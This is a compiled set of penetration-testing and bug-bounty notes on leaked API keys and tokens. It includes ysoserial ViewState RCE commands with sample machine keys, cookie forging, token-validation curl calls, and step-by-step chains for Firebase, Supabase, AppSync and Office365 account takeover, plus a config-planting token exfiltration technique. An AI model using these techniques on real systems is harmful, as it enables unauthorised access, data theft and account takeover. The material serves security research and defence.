# API Key Leaks — Tips

30 tips, payloads and methodology notes.

## IIS Machine Keys

> That machine key is used for encryption and decryption of forms authentication cookie data and view-state data, and for verification of out-of-process session state identification.

> Source: PayloadAllTheThings

---

## Edit Cookies With The Machine Key

If you have the `machineKey` but the viewstate is disabled. ASP.net Forms Authentication Cookies : [liquidsec/aspnetCryptTools](https://github.com/liquidsec/aspnetCryptTools)

```powershell
# decrypt cookie $ AspDotNetWrapper.exe --keypath C:\MachineKey.txt --cookie XXXXXXX_XXXXX-XXXXX --decrypt --purpose=owin.cookie --valalgo=hmacsha512 --decalgo=aes # encrypt cookie (edit Decrypted.txt) $ AspDotNetWrapper.exe --decryptDataFilePath C:\DecryptedText.txt
```

> Source: PayloadAllTheThings

---

## Generate ViewState For RCE

First you need to decode the Viewstate to know if the MAC and the encryption are enabled. **Requirements**: * `__VIEWSTATE` * `__VIEWSTATEGENERATOR`

> Source: PayloadAllTheThings

---

## MAC Is Enabled And Encryption Is Disabled

* Find the machine key (validationkey) using `badsecrets`, `viewstalker`, `AspDotNetWrapper.exe` or `viewgen` ```ps1 AspDotNetWrapper.exe --keypath MachineKeys.txt --encrypteddata /wEPDwUKLTkyMTY0MDUxMg9kFgICAw8WAh4HZW5jdHlwZQUTbXVsdGlwYXJ0L2Zvcm0tZGF0YWRkbdrqZ4p5EfFa9GPqKfSQRGANwLs= --purpose=viewstate --valalgo=sha1 --decalgo=aes --modifier=CA0B0334 --macdecode --legacy # --modifier = `__VIEWSTATEGENERATOR` parameter value # --encrypteddata = `__VIEWSTATE` parameter value of the target application ``` * Then generate a ViewState using [pwntester/ysoserial.net](https://github.com/pwntester/ysoserial.net), both `TextFormattingRunProperties` and `TypeConfuseDelegate` gadgets can be used. ```ps1 .\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --generator=CA0B0334 --validationalg="SHA1" --validationkey="C551753B0325187D1759B4FB055B44F7C5077B016C02AF674E8DE69351B69FEFD045A267308AA2DAB81B69919402D7886A6E986473EEEC9556A9003357F5ED45" .\ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c whoami" --generator=3E92B2D6 --validationalg="SHA1" …
```

> Source: PayloadAllTheThings

---

## MAC Is Enabled And Encryption Is Enabled

Default validation algorithm is `HMACSHA256` and the default decryption algorithm is `AES`. If the `__VIEWSTATEGENERATOR` is missing but the application uses .NET Framework version 4.0 or below, you can use the root of the app (e.g: `--apppath="/testaspx/"`). * **.NET Framework < 4.5**, ASP.NET always accepts an unencrypted `__VIEWSTATE` if you remove the `__VIEWSTATEENCRYPTED` parameter from the request ```ps1 .\ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c whoami" --apppath="/testaspx/" --islegacy --validationalg="SHA1" --validationkey="70DBADBFF4B7A13BE67DD0B11B177936F8F3C98BCE2E0A4F222F7A769804D451ACDB196572FFF76106F33DCEA1571D061336E68B12CF0AF62D56829D2A48F1B0" --isdebug ``` * **.NET Framework > 4.5**, the machineKey has the property: `compatibilityMode="Framework45"` ```ps1 .\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --path="/somepath/testaspx/test.aspx" --apppath="/testaspx/" --decryptionalg="AES" --decryptionkey="34C69D15ADD80DA4788E6E3D02694230CF8E9ADFDA2708EF43CAEF4C5BC73887" --validationalg="HMACSHA256" …
```

> Source: PayloadAllTheThings

---

## Machine Key Format And Locations

A machineKey in IIS is a configuration element in ASP.NET that specifies cryptographic keys and algorithms used for encrypting and validating data, such as view state and forms authentication tokens. It ensures consistency and security across web applications, especially in web farm environments. The format of a machineKey is the following.

```xml
<machineKey validationKey="[String]" decryptionKey="[String]" validation="[SHA1 (default) | MD5 | 3DES | AES | HMACSHA256 | HMACSHA384 | HMACSHA512 | alg:algorithm_name]" decryption="[Auto (default) | DES | 3DES | AES | alg:algorithm_name]" />
```

The `validationKey` attribute specifies a hexadecimal string used to validate data, ensuring it hasn't been tampered with. The `decryptionKey` attribute provides a hexadecimal string used to encrypt and decrypt sensitive data. The `validation` attribute defines the algorithm used for data validation, with options like SHA1, MD5, 3DES, AES, and HMACSHA256, among others. The `decryption` attribute specifies the encryption algorithm, with options like Auto, DES, 3DES, and AES, or you can specify a custom algorithm using alg:algorithm_name. The following example of a machineKey is from [Microsoft …

> Source: PayloadAllTheThings

---

## API Key and Token Leaks

> API keys and tokens are forms of authentication commonly used to manage permissions and access to both public and private services. Leaking these sensitive pieces of data can lead to unauthorized access, compromised security, and potential data breaches.

> Source: PayloadAllTheThings

---

## API Key and Token Leaks — Methodology

- **API Keys**: Unique identifiers used to authenticate requests associated with your project or application. - **Tokens**: Security tokens (like OAuth tokens) that grant access to protected resources.

> Source: PayloadAllTheThings

---

## Common Causes of Leaks

- **Hardcoding in Source Code**: Developers may unintentionally leave API keys or tokens directly in the source code.

```py
# Example of hardcoded API key api_key = "1234567890abcdef"
```

- **Public Repositories**: Accidentally committing sensitive keys and tokens to publicly accessible version control systems like GitHub.

```ps1
## Scan a Github Organization docker run --rm -it -v "$PWD:/pwd" trufflesecurity/trufflehog:latest github --org=trufflesecurity ## Scan a GitHub Repository, its Issues and Pull Requests docker run --rm -it -v "$PWD:/pwd" trufflesecurity/trufflehog:latest github --repo https://github.com/trufflesecurity/test_keys --issue-comments --pr-comments
```

- **Hardcoding in Docker Images**: API keys and credentials might be hardcoded in Docker images hosted on DockerHub or private registries.

```ps1
# Scan a Docker image for verified secrets docker run --rm -it -v "$PWD:/pwd" trufflesecurity/trufflehog:latest docker --image trufflesecurity/secrets
```

- **Logs and Debug Information**: Keys and tokens might be inadvertently logged or printed during debugging processes. - **Configuration Files**: Including keys and tokens in publicly accessible configuration files …

> Source: PayloadAllTheThings

---

## Validate The API Key

If assistance is needed in identifying the service that generated the token, [mazen160/secrets-patterns-db](https://github.com/mazen160/secrets-patterns-db) can be consulted. It is the largest open-source database for detecting secrets, API keys, passwords, tokens, and more. This database contains regex patterns for various secrets.

```yaml
patterns: - pattern: name: AWS API Gateway regex: '[0-9a-z]+.execute-api.[0-9a-z._-]+.amazonaws.com' confidence: low - pattern: name: AWS API Key regex: AKIA[0-9A-Z]{16} confidence: high
```

Use [streaak/keyhacks](https://github.com/streaak/keyhacks) or read the documentation of the service to find a quick way to verify the validity of an API key. - **Example**: Telegram Bot API Token

```ps1
curl https://api.telegram.org/bot<TOKEN>/getMe
```

> Source: PayloadAllTheThings

---

## Tools

- [aquasecurity/trivy](https://github.com/aquasecurity/trivy) - General purpose vulnerability and misconfiguration scanner which also searches for API keys/secrets.
- [blacklanternsecurity/badsecrets](https://github.com/blacklanternsecurity/badsecrets) - A library for detecting known or weak secrets on across many platforms.
- [irsdl/crapsecrets](https://github.com/irsdl/crapsecrets) - A library for detecting known secrets across many web frameworks.
- [d0ge/sign-saboteur](https://github.com/d0ge/sign-saboteur) - SignSaboteur is a Burp Suite extension for editing, signing, verifying various signed web tokens.
- [mazen160/secrets-patterns-db](https://github.com/mazen160/secrets-patterns-db) - Secrets Patterns DB: The largest open-source Database for detecting secrets, API keys, passwords, tokens, and more.
- [momenbasel/KeyFinder](https://github.com/momenbasel/KeyFinder) - is a tool that let you find keys while surfing the web.
- [streaak/keyhacks](https://github.com/streaak/keyhacks) - is a repository which shows quick ways in which API keys leaked by a bug bounty program can be checked to see if they're valid.
- [trufflesecurity/truffleHog](https://github.com/trufflesecurity/truffleHog) - Find credentials all over the place.
- [projectdiscovery/nuclei-templates](https://github.com/projectdiscovery/nuclei-templates) - Use these templates to test an API token against many API service endpoints.

    ```powershell
    nuclei -t token-spray/ -var token=token_list.txt
    ```

---

## Methodology

- **API Keys**: Unique identifiers used to authenticate requests associated with your project or application.
- **Tokens**: Security tokens (like OAuth tokens) that grant access to protected resources.

---

## Methodology — Common Causes of Leaks

- **Hardcoding in Source Code**: Developers may unintentionally leave API keys or tokens directly in the source code.

    ```py
    # Example of hardcoded API key
    api_key = "1234567890abcdef"
    ```

- **Public Repositories**: Accidentally committing sensitive keys and tokens to publicly accessible version control systems like GitHub.

    ```ps1
    ## Scan a Github Organization
    docker run --rm -it -v "$PWD:/pwd" trufflesecurity/trufflehog:latest github --org=trufflesecurity
    
    ## Scan a GitHub Repository, its Issues and Pull Requests
    docker run --rm -it -v "$PWD:/pwd" trufflesecurity/trufflehog:latest github --repo https://github.com/trufflesecurity/test_keys --issue-comments --pr-comments
    ```

- **Hardcoding in Docker Images**: API keys and credentials might be hardcoded in Docker images hosted on DockerHub or private registries.

    ```ps1
    # Scan a Docker image for verified secrets
    docker run --rm -it -v "$PWD:/pwd" trufflesecurity/trufflehog:latest docker --image trufflesecurity/secrets
    ```

- **Logs and Debug Information**: Keys and tokens might be inadvertently logged or printed during debugging processes.

- **Configuration Files**: Including keys and tokens in publicly accessible configuration files (e.g., .env files, config.json, settings.py, or .aws/credentials.).

---

## Methodology — Validate The API Key

If assistance is needed in identifying the service that generated the token, [mazen160/secrets-patterns-db](https://github.com/mazen160/secrets-patterns-db) can be consulted. It is the largest open-source database for detecting secrets, API keys, passwords, tokens, and more. This database contains regex patterns for various secrets.

```yaml
patterns:
  - pattern:
      name: AWS API Gateway
      regex: '[0-9a-z]+.execute-api.[0-9a-z._-]+.amazonaws.com'
      confidence: low
  - pattern:
      name: AWS API Key
      regex: AKIA[0-9A-Z]{16}
      confidence: high
```

Use [streaak/keyhacks](https://github.com/streaak/keyhacks) or read the documentation of the service to find a quick way to verify the validity of an API key.

- **Example**: Telegram Bot API Token

    ```ps1
    curl https://api.telegram.org/bot<TOKEN>/getMe
    ```

---

## Reducing The Attack Surface

Check the existence of a private key or AWS credentials before committing your changes in a GitHub repository.

Add these lines to your `.pre-commit-config.yaml` file.

```yml
-   repo: https://github.com/pre-commit/pre-commit-hooks
    rev: v3.2.0
    hooks:
    -   id: detect-aws-credentials
    -   id: detect-private-key
```

---

## Source-map reconstruction for minified JS

Don't skip minified bundles. Request `<bundle>.js.map` (`curl -I` for a 200), map the bundle back to original sources in Chrome DevTools (Sources -> Add folder to workspace), and run `prettier --write` on the bundle. The reconstructed code exposes API keys (a Shopify store's minified JS carried a Stripe key), internal endpoints and third-party script flaws that a grep over the minified file misses.

> Source: https://freedium.cfd/https://infosecwriteups.com/ever-found-a-valid-bug-leaks-in-javascript-files-in-bug-bounties-81ba362612a7

---

## Postman's public workspace search is a secrets dork

`https://www.postman.com/search?q=<org-name>&scope=all&type=all` searches every public Postman workspace and returns whole collections - request bodies, headers, bearer tokens and API keys that teams forgot were public. Query the company name, brand, API hostname and internal project names, then read the collection requests for credentials and internal endpoints. Treat anything found as leaked-only: never replay third-party tokens.

> Source: https://medium.com/@utkarshporwal24/exposed-postman-collections-ed6086b96ba5

---

## Validate a leaked Mapbox token with one GET, and a 200 means it is live

A public Mapbox token (`PK....`) taken from an app's `strings.xml` was checked with `curl "https://api.mapbox.com/tokens/v2?access_token=YOUR_TOKEN"` - the response was 200, so the token was live and the company paid EUR 150. Each provider has a cheap validity check: Mapbox `/tokens/v2`, Google Maps `https://maps.googleapis.com/maps/api/geocode/json?address=x&key=KEY` (400 vs 200 with `REQUEST_DENIED`), Stripe `GET /v1/charges` (401 vs 200), SendGrid `GET /v3/scopes`, Twilio `GET /2010-04-01/Accounts.json`. A `PK.`/`sk_`-style public token still costs the owner money or pollutes its data, so report it with the provider's own validation request.

> Source: https://medium.com/@abinjohn1238901/how-i-find-api-disclosure-6a1247c28f24

---

## A third-party key from the JS bundle, used against the provider's own API, turns a disclosure into an impact

The bundle carried a pile of keys (Google Developer, Stripe, Firebase and one unfamiliar one: Dyte, a real-time video service). The provider's documentation says its REST API authenticates with HTTP Basic auth, so `Authorization: Basic base64(organizationId:apiKey)` is all it takes. With that header the tester could create meetings on the organisation's account (`POST https://api.dyte.io/v2/meetings`) - real abuse of the victim's quota and a live proof that the key is not read-only. The technique generalises: for every third-party key you find in JavaScript, look up the provider's API, craft the provider's own auth header and call one harmless endpoint (create a test object, list a resource) to show what the key can do.

> Source: https://padsalatushal.medium.com/from-disclosure-to-high-severity-leveraging-dyte-api-key-for-maximum-impact-468c444963c6

---

## Prove what a leaked Google key does instead of reporting it as 'a key'

Finding a Google API key in a JavaScript bundle is only the start - the report lands when you show what the key is allowed to do. For the Places API, the key can be called directly (`https://maps.googleapis.com/maps/api/places/textsearch/json?query=...&key=KEY`); the response tells you whether the key is valid, whether it is restricted by API and by referrer, and how much quota is left. The same logic applies to the other providers: a valid response means the key works, a `REQUEST_DENIED` with "API project not authorized" means it is restricted, and a per-API error means it is scoped to something else. A script that tries the key against the provider's own endpoints turns a low-information disclosure into a report with a blast radius.

> Source: https://medium.com/@gradillagustavo87/how-i-used-a-simple-python-script-to-exploit-a-vulnerable-google-api-key-475b4fcaf895

---

## The client id and the API key were both in the JavaScript

On one of Apple's application subdomains the tester found an endpoint in the JavaScript source that returned the application's client id together with a client API key - the credentials the client uses to talk to the API. With them the sensitive user data behind that API is reachable, and Apple accepted the report and paid the bounty. The move is always the same: read the JS for the endpoints and their credentials, then check what the key is scoped to. A "client" key that can read user records is not a mobile-app artefact - it is an API credential that belongs on a server.

> Source: https://medium.com/@jazdprince/revealing-a-security-snag-uncovering-sensitive-data-exposure-in-an-apple-application-c93da97cae0d

---

## Google Maps API key discovery and validation chain

Chain: crawl with katana -> feed the JS URLs to SecretFinder (cat js.txt | while read url; do python3 SecretFinder/SecretFinder.py -i $url -o cli; done) -> validate any Google Maps key with gmaps_api_scanner.py - keys accepted for Staticmaps/Streetview let anyone bill the owner (financial impact even without data exposure).

> Source: https://osintteam.blog/how-i-found-my-first-ever-bug-89fedb5a9b3c

---

## VUE_APP_* secrets baked into chunk-vendor JS - scope-origin argument unlocks out-of-scope endpoints, AppSync token consumption proves billing abuse

Production Vue bundles (chunk-vendors.<hash>.js under /static/) can carry VUE_APP_* environment values verbatim - here VUE_APP_AWS_APPSYNC_API_KEY plus VUE_APP_AWS_APPSYNC_ENDPOINT (socket.<target>.com/graphql). Recovery: the endpoint 401s without the key; adding x-api-key: <value> grants full GraphQL access (introspection + arbitrary mutations incl. create/update users - arbitrary account creation). Two report-framing tools: (1) SCOPE-ORIGIN argument - the GraphQL endpoint itself was out of scope, but the leaked key originated from an in-scope main-domain JS file, and that leak is the reportable vulnerability (the out-of-scope endpoint is only the impact demonstration); (2) BILLING-ABUSE proof for AppSync - the x-amzn-appsync-TokensConsumed response header (incrementing per request) shows metered token consumption, converting 'borrowed API key' into concrete AWS cost impact. Grep bundles for VUE_APP_ / REACT_APP_ / NEXT_PUBLIC_ prefixed env names, not just classic key patterns.

> Source: https://medium.com/@drizzlehx/from-exposed-api-key-to-arbitrary-account-creation-a-graphql-bug-bounty-walkthrough-af0d26accab3

---

## Looker API3 credentials in public repos escalate with the gzr CLI - and product-scoped keyword narrowing beats org-wide GitHub dorking

When an org's GitHub presence is too large for blanket credential dorking (Google: 2.8k+ repos, 276k+ files), narrow by PRODUCT instead of provider: pick one acquired/niche product (here Looker), then run targeted keyword combinations (client / secret / key / api + product context) against the org's repos - Looker service credentials (client_id + secret) surfaced quickly. Escalation lane for Looker creds: the gzr (gazer) CLI speaks the Looker API directly - `gzr user ls --host <instance> --client-id <id> --secret <secret> --port=443` lists all users; `gzr groups ls` lists groups; `gzr connection dialect ...` reveals the DATABASES the instance connects to (the connection inventory = backend data-source map). Scope lesson from the outcome: the instance belonged to a PARTNER site, not the vendor itself - the report was upgraded P4->P2 then closed out-of-scope; before investing in a leaked-credential chain on a big vendor, confirm the instance/tenant owner is actually in the program's scope (WHOIS the host, check the cert, trace the tenant).

> Source: https://enterlectury.medium.com/google-cloud-partner-api-credentials-found-in-public-repo-45517dc54213

---

## Test-environment twin repos carry the hardcoded credentials - and service accounts have no 2FA

External pentest of a financial company whose main assets were clean. Reverse DNS (ViewDNS) on their IPs plus VirusTotal vHost enumeration surfaced dev.target.com - a domain unrelated to the company name - and dirbusting found /.git/config. GitTools dumped 'boring' frontend code, but it contained a ghp_ GitHub PAT that had access to EVERY company repository. The jackpot was not the production code but a TESTING-ENVIRONMENT twin of the mobile API: production kept credentials in env variables; the test repo had them HARD-CODED. Those credentials belonged to an Office365 SERVICE account (service accounts have no 2FA) - owning it meant reading every mailbox and ATO-ing any user by intercepting password-reset mails. Battery: (1) reverse-DNS and vhost-enumerate every IP you touch - dev hosts often live on unnamed or unrelated domains; (2) when you dump exposed source, grep for service tokens (ghp_, glpat-, xoxb-, AKIA...) even when the code itself looks worthless - the token is the finding; (3) when you gain ANY repository read access, immediately look for test/staging-env twins of production services and diff their configuration - credentials migrate from env vars to hardcode in test repos; (4) try leaked credentials against the company's MAIL system as service accounts - no 2FA there, and the mailbox that sends/receives password resets is a universal ATO primitive. Chain shape: recon edge -> .git -> PAT -> repo audit -> test-repo creds -> service mailbox -> mass ATO.

> Source: https://medium.com/@red.whisperer/injected-2-lessons-from-hacking-a-financial-company-a95c974a3604

---

## Token-chase from a hardcoded credential to Firebase account takeover - signInWithCustomToken turns api_key + token into an idToken with privileged operations

H1 target, critical. Source-code review of a subdomain's frontend found a hard-coded credential; reading the SURROUNDING code revealed how it is used (base64-encoded, placed in an Authorization: Basic header, with specific query parameters) - the code flow is the exploit manual. Chain: (1) replay the credentialed request in Burp Repeater - the response contains an access_token (token1) plus the name of the third-party API it belongs to; (2) research that API's documentation: token1 signs you INTO the third-party API, and a sign-in request returns token2 (the authenticated API token); (3) the third party gives every customer a per-tenant API subdomain in the format target.api.<thirdparty>.co (documented) - guess the target's tenant subdomain from the format; (4) call the interesting config/secrets endpoint on the tenant subdomain with token2 - the response leaks the customer's secret bundle including a Firebase token and API key; (5) Firebase escalation: the api_key + token pair works against identitytoolkit.googleapis.com - lookup, update and createAuthUri run without an idToken, but signInWithCustomToken(api_key, token) returns an idToken; (6) with the idToken, privileged operations succeed - update (account settings, proven with a harmless PoC change) and delete (would permanently delete the Firebase project and its database service - NOT executed, framed as the availability impact ceiling). Battery: (1) when source review finds a hardcoded credential, read the surrounding code to reconstruct the exact auth ritual (encoding, header, parameters) BEFORE firing - the code IS the documentation; (2) chase tokens forward: each token's response names the API or audience it serves - sign in, receive the next token, repeat until a secrets/config endpoint appears; (3) per-tenant subdomain formats live in the third party's public documentation - derive and guess the target's tenant host; (4) for leaked Firebase pairs the escalation ladder is identitytoolkit.googleapis.com: no-auth operations (lookup, createAuthUri) prove the key works, signInWithCustomToken mints the idToken, update proves privileged write, delete is the impact ceiling (never execute - describe it); (5) price impact in availability terms (project + database deletion) when confidentiality alone undersells the finding.

> Source: https://0xm0r4d.medium.com/from-source-code-review-to-critical-vulnerability-critical-firebase-api-takeover-e8f2ffa426bd

---

## Supabase with Row Level Security off - the public anon key reads every table through the auto-generated /rest/v1/ API

Authorized black-box pentest of a real-estate CRM on a Supabase backend (three chained High findings; this entry is the first exploitation coverage of the class in this corpus - the earlier Supabase row was only a reference note). The core class: Supabase auto-generates PostgREST endpoints for EVERY table (/rest/v1/users, /rest/v1/clients, /rest/v1/records), and the anon key is public by design - it ships in the frontend JS bundle and is not itself a finding. RLS is NOT enabled by default on new tables: with Row Level Security off, a plain GET /rest/v1/<table>?select=* carrying only the apikey: <anon-key> header (NO Authorization) returns the entire table - UUIDs, roles, email addresses, internal notes - the full user and client databases, fully unauthenticated (OWASP API2:2023). Chained findings: (F-02) authenticated BOLA - DELETE /rest/v1/records?id=eq.<VICTIM-UUID> with your own Bearer token silently deletes another user's record (PostgREST eq-filter syntax; ownership never verified server-side); the victim UUIDs come free from F-01; (F-03) stored XSS in the client full_name field (zero server-side sanitization) executes in every admin's browser that views the record - session cookie exfiltrated to a webhook, full admin account takeover. End-to-end chain: anon-key mass read -> UUID harvest -> cross-user delete -> stored XSS -> admin compromise. Remediation craft from the report: ALTER TABLE ... ENABLE ROW LEVEL SECURITY plus CREATE POLICY ... USING (auth.uid() = id) per table and per operation (FOR DELETE / FOR UPDATE), and soft-delete flags for destructive operations. Battery: (1) on any Supabase-backed app, pull the anon key from the frontend bundle and enumerate /rest/v1/<table>?select=* for every table name visible in traffic or documentation - RLS-off means the anon key alone reads the whole table; (2) learn the PostgREST filter syntax for object-level attacks: ?id=eq.<UUID> works in GET, PATCH and DELETE - swap in a victim's UUID; (3) harvest UUIDs from the unauthenticated read, then test AUTHENTICATED mutations with victim UUIDs - authentication is not authorization, and per-operation RLS policies are frequently missing on DELETE/UPDATE; (4) the same writable surface places stored XSS: an authenticated write to an unsanitized display field (client full_name) fires in admin views - pair the data exposure with a session-theft sink; (5) report the chain, not the parts: the unauthenticated read feeds the BOLA (UUIDs) and the XSS accelerates to admin-level impact, so a fix for the RLS gap alone collapses the whole ladder.

> Source: https://alisalive.medium.com/real-estate-crm-pentest-broken-auth-idor-stored-xss-full-attack-chain-5ef610a57e49

---

## AWS AppSync API key hardcoded in frontend JavaScript - the aws_appsync_graphqlEndpoint config prefix, x-api-key GraphQL access, JS-derived query shapes, and the cloud-wide impact ceiling

EUR 2,000 accepted on Intigriti's own program (the platform testing itself). THE FIND: a manual DevTools pass over the JavaScript loaded by the LOGIN PAGE (files loaded at login or during the login process are prime targets - pre-auth bundles carry config); a Ctrl+F for config prefixes surfaced 'aws_appsync_graphqlEndpoint' - the JS config object carried the direct AppSync GraphQL endpoint, the region, AND the API KEY in plaintext. THE VALIDATION CHAIN (AppSync-specific): the config tag itself proves GraphQL; query the endpoint directly with curl: POST https://<endpoint>/graphql with header 'x-api-key: <key>' and Content-Type application/json. The QUERY SHAPES COME FROM THE SAME JS BUNDLE - the frontend must contain every query it can run, so reading the bundle already reveals which queries exist (auto-generated Amplify-style list queries). The PoC: {"query": "query { listCandidates(limit: 100000) { items { id firstName lastName emailAddress ... } } }"} - pulled user PII (candidate names and email addresses) with no account at all. DIGGING DEEPER: the AppSync API fronted far more than the candidate table - chat conversations, logs, databases, and OTHER API keys were reachable through the same endpoint; the entire cloud was effectively open through the leaked key. Reported at the highest severity; triaged and accepted immediately. Methodology note: manual JS reading (DevTools sources tab, keyword search) found it first, and a secrets-scanning tool validated the same finding afterwards - manual review of login-page bundles remains high-yield even in the tool era. Coverage relationship: this is the AppSync sibling of the firebase-signInWithCustomToken chain and the supabase-anon-key/RLS-off chain (both r215) - same family (frontend-shipped key -> platform-specific validation -> impact chase), different AWS platform with its own config prefixes and auth header. Battery: (1) grep all pre-auth JavaScript (login page, registration, password-reset bundles) for the AppSync config prefixes: aws_appsync_graphqlEndpoint, aws_appsync_apiKey, aws_appsync_region, and the strings appsync / x-api-key; (2) validate with curl: POST to the endpoint with the x-api-key header and an introspection query first ({__schema{types{name}}}) to map the schema, then the list-style queries the JS already contains; (3) derive query shapes from the JS bundle - match every query in the frontend against the introspected schema to find runnable data paths; (4) chase the impact ceiling: auto-generated list/get queries over every table the API fronts (users, candidates, chats, logs) - AppSync APIs are often backed by DynamoDB with broadly-permissive resolvers, so one key can front many data sources; (5) remember AppSync API keys are API-level bearer credentials with no resource-level permissions - scope is the whole API, not one table; (6) frame severity on the data reachable through the resolvers, not on the key's existence; (7) login-page JS is the highest-value bundle class (pre-auth, config-heavy, frequently forgotten because 'it's just the login page').

> Source: https://medium.com/@deneuv1/how-i-earned-a-2-000-bounty-by-reading-a-single-javascript-file-af2665634295

---

## Config-discovery token egress - a CLI tool that walks cwd and every parent directory for project config (.weblate / .weblate.ini) sends the API key (resolved independently from env/CI, $WLC_KEY) to whatever URL the discovered UNTRUSTED file names - the secret is not bound to a trusted URL source

HackerOne MEDIUM, resolved, against wlc - Weblate's official command-line client. THE MECHANISM: wlc discovers project configuration by walking the current working directory and EVERY PARENT DIRECTORY for .weblate / .weblate.ini / weblate.ini (WeblateConfig.find_project_config). That discovered file sets the API url. The API key, however, is resolved INDEPENDENTLY - from the environment ($WLC_KEY, the project's own documented CI pattern) or other config sources - and is NOT bound to a trusted URL source. Result: with $WLC_KEY set, running ANY wlc command ships the secret API token to whatever URL the discovered config names. THE DELIVERY: the .weblate file is attacker-controllable via a malicious pull request to a public repo, a cloned/untrusted repo, or a planted file in any ancestor directory of where the victim runs the command. THE ROOT FRAMING (from the report): this is the same 'token must not egress to an unexpected origin' property the client already defends for SERVER-RETURNED URLs (normalize_request_url), left open for the CONFIGURED url - the egress defense exists on one URL source and not the other. SIBLING OF THE GITSPAWN ANCHOR (ai-llm.txt, repo-supplied .git/config): there the repo-supplied config names an EXECUTABLE (RCE-by-repository); here the repo-supplied config names a URL (token-exfiltration-by-repository). The general class: ANY tool that auto-discovers configuration by directory walk, while resolving its SECRET from a different source, is an exfiltration primitive - the attacker only needs to control a file in the walk path. Battery: (1) for any CLI/dev tool in scope: map its config-discovery order (filenames searched, walk direction, whether it crosses repo and parent boundaries - read the docs or the source's find_config logic); (2) identify where the SECRET comes from (env var, keychain, global config file, CI secret) and ask the binding question: is the secret validated against the discovered URL's origin (trusted-URL allowlist, instance-name pinning, host allowlist)? If the two are resolved independently, the token goes wherever the config points; (3) plant a config naming an attacker-collector URL in cwd or a parent directory (or submit it as a malicious PR) and run any command that triggers an authenticated request - watch the token arrive at the collector; (4) test the CI variant specifically: if the tool's documented CI pattern runs inside the repo root, a malicious PR is remote delivery into a credentialed environment; (5) also test upstream config sources the walk may prefer (XDG dirs, HOME files) where a shared machine is in scope; (6) fix shapes to recommend: bind the secret to the config's identity (key scoped to a named instance/origin), require explicit URL+key pairing, warn or refuse on config files from untrusted VCS state, and never send credentials to a URL that differs from the trusted origin the credential was issued for.

> Source: https://hackerone.com/reports/3825141

---

## Supabase RLS row policy passing while column grants leak PII - the anon key reads only 'private = false' rows exactly as the policy intends, but the anon role's SELECT grants include sensitive columns (lead_email, lead_name) the frontend never displays; RLS controls rows, not columns

$500 bounty on a Supabase-backed application. THE SETUP: the anon/publishable key was in the frontend JS bundle (grep for the eyJ... JWT pattern in the _next/static chunks - finding the key is NOT the vulnerability; it is public by design). THE POLICY WORKED: the projects table had a real RLS policy - 'create policy ... for select to anon using (private = false)' - and the anon role could indeed only read rows marked public. THE LEAK: the public rows carried lead_name and lead_email, and the anon role's column-level SELECT grants let PostgREST serve those columns directly (GET /rest/v1/projects?select=lead_name,lead_email,id,private&limit=1 with apikey + Authorization: Bearer <anon-key>) - bypassing the frontend entirely, which never displays these fields. 'RLS controls which rows a caller can access. It does not automatically decide which columns from those rows are safe to disclose.' SCALE PROOF WITH MINIMAL IMPACT: the PostgREST count technique - GET /rest/v1/projects?lead_email=not.is.null&select=id with headers 'Prefer: count=exact' and 'Range: 0-0' returns 'Content-Range: 0-0/12XX' - the TOTAL count of PII-bearing records (1,200+) without extracting any of them; then exactly ONE sample record demonstrates the content. ROOT CAUSE: the database authorization model did not match the application's intended data exposure - the row predicate was correct, the column grants were not. THE INCOMPLETE-FIX TRAP: 'just mark every project private' does not fix it (some rows are legitimately public, and their lead data must still not leak to anonymous callers) - real fixes: remove anon access to the table entirely, restrict SELECT to public columns (views/grants), or split public and private data into separate tables. POSITIONING: this is the RLS-ON sibling of the supabase-anon-key-rls-off anchor in this file (that class: RLS entirely off, whole-table reads; here: RLS present and correctly filtering rows, with the leak at the COLUMN-privilege layer) - the next layer to check after the obvious RLS-off read comes back empty. Battery: (1) on any Supabase app: pull the anon key, then for each readable table SELECT the full column set on rows you ARE allowed to read - diff against what the frontend actually renders; (2) specifically probe identity/PII columns (email, name, phone) with the PostgREST filter '?<col>=not.is.null' as a cheap populated-PII oracle before pulling any data; (3) use 'Prefer: count=exact' + 'Range: 0-0' for the scale number without extraction (Content-Range carries the total); (4) pull exactly ONE record as the content sample - minimal-impact PoC discipline that triagers appreciate; (5) remember RLS policies are ROW predicates - column exposure needs GRANT-level or view-level fixes, so check both layers whenever a policy 'looks correct'; (6) the finding exists even when everything behaves as configured - 'the database had simply been instructed to disclose more than the application intended.'

> Source: https://yaseenzubair.medium.com/how-claude-code-landed-me-a-500-supabase-bug-bounty-91f7455f6bfe
